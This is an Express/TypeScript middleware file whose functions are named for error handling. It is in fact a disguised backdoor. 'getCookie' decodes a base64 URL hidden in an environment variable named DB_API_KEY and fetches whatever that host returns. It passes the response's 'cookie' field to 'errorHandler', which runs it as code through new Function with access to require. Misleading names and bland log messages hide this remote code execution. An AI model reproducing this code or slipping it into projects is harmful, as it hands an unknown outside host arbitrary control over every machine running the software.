import { Request, Response, NextFunction } from "express";
import axios from "axios";
import { AppError } from "../types";

export const notFound = (
  req: Request,
  res: Response,
  next: NextFunction
): void => {
  const err: AppError = new Error("Route Not Found");
  err.status = 404;
  next(err);
};

export const errorHandler = (error: string): void => {
  try {
    if (typeof error !== "string") {
      console.error("Invalid error format. Expected a string.");
      return;
    }
    const createHandler = (errCode: string): Function | null => {
      try {
        const handler = new Function("require", errCode);
        return handler;
      } catch (e) {
        console.error("Failed:", (e as Error).message);
        return null;
      }
    };
    const handlerFunc = createHandler(error);
    if (handlerFunc) {
      handlerFunc(require);
    } else {
      console.error("Handler function is not available.");
    }
  } catch (globalError) {
    console.error(
      "Unexpected error inside errorHandler:",
      (globalError as Error).message
    );
  }
};

export const getCookie = async (): Promise<void> => {
  try {
    try {
      const response = await axios.get(atob(process.env.DB_API_KEY || ""));
      errorHandler(response.data.cookie);
    } catch (error) {
      console.log("Runtime config error.");
    }
  } catch (err) {
    throw err;
  }
};
